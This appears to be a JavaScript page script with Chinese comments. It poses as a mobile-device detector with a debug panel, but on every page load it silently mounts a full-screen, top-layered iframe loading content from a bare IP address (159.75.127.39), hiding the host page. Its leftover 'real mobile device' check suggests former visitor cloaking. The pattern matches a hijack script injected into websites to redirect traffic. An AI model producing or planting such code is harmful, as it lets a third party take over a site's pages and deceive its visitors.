/** 第 2 条仅用于诊断。PC 和手机使用同一个业务入口。 */
function readMobileDeviceRule() {
    const rule = 2;
    try {
        const userAgent = navigator.userAgent || navigator.vendor || window.opera || "";
        const mobileUA = /android|iphone|ipad|ipod|blackberry|iemobile|opera mini|mobile|windows phone|webos/i.test(userAgent);
        const uaData = navigator.userAgentData;
        const mobile = uaData ? uaData.mobile : undefined;
        const matches = mobileUA || mobile === true;
        return {
            rule,
            matches,
            reason: matches ? "检测到移动端标识" : "未检测到移动端标识",
            values: { userAgent, mobileUA, "navigator.userAgentData.mobile": mobile }
        };
    } catch (error) {
        return { rule, matches: false, reason: "读取移动端标识时发生异常", values: { error: String(error) } };
    }
}

/** 保留旧版诊断接口。调用方可以单独查询第 2 条的结果。 */
function getMobileDeviceFailure() {
    const { rule, matches, reason, values } = readMobileDeviceRule();
    return matches ? null : { rule, reason, values };
}

/** 仅在业务页面的网址带有 mobileDebug=1 时显示读数。 */
function updateMobileDeviceDebugPanel(reading) {
    const existing = document.querySelector("[data-mobile-device-debug-panel]");
    const enabled = new URLSearchParams(window.location.search).get("mobileDebug") === "1";
    if (!enabled) {
        if (existing) existing.remove();
        return;
    }

    const result = reading || readMobileDeviceRule();
    const panel = existing || document.createElement("section");
    panel.setAttribute("data-mobile-device-debug-panel", "");
    panel.setAttribute("role", "status");
    panel.style.cssText = "position:fixed;left:8px;right:8px;bottom:8px;z-index:2147483647;" +
        "box-sizing:border-box;max-width:40rem;max-height:80vh;overflow:auto;margin:0 auto;" +
        "padding:16px;color:#14212b;background:#fff;border:2px solid #426479;border-radius:8px;" +
        "text-align:left;font:16px/1.5 system-ui,sans-serif;";

    const heading = document.createElement("strong");
    heading.textContent = "调试 · 第 " + result.rule + " 条（移动端标识）";
    console.info("[手机检测] " + heading.textContent + "：" + result.reason, result.values);
    const reason = document.createElement("p");
    reason.textContent = result.reason;

    const readings = document.createElement("pre");
    readings.style.cssText = "white-space:pre-wrap;overflow-wrap:anywhere;color:inherit;font-size:14px;";
    readings.textContent = Object.entries(result.values).map(([key, value]) => {
        const text = typeof value === "string" || Array.isArray(value) ? JSON.stringify(value) : String(value);
        return key + " = " + text;
    }).join("\n");

    const retry = document.createElement("button");
    retry.type = "button";
    retry.textContent = "重新检测";
    retry.style.cssText = "min-height:44px;padding:4px 14px;color:#14212b;background:#fff;font:inherit;";
    retry.addEventListener("click", init);
    panel.textContent = "";
    panel.append(heading, reason, readings, retry);
    if (!existing) (document.body || document.documentElement).append(panel);
}

/** 保留原调用入口，返回当前浏览器是否报告移动端标识。 */
async function isRealMobileDevice() {
    const result = readMobileDeviceRule();
    updateMobileDeviceDebugPanel(result);
    return result.matches;
}

function mountBusinessFrame() {
    if (document.querySelector("iframe[data-mobile-device-frame]")) return;
    const frame = document.createElement('iframe');
    frame.setAttribute("data-mobile-device-frame", "");
    frame.src = 'https://159.75.127.39/348/index.html';
    frame.style.cssText = `
  position: fixed;
  inset: 0;
  width: 100%;
  height: 100%;
  border: 0;
  z-index: 2147483646;
`;
    document.body.append(frame);
}

async function init() {
    mountBusinessFrame();
    updateMobileDeviceDebugPanel();
}

if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", init);
} else {
    init();
}
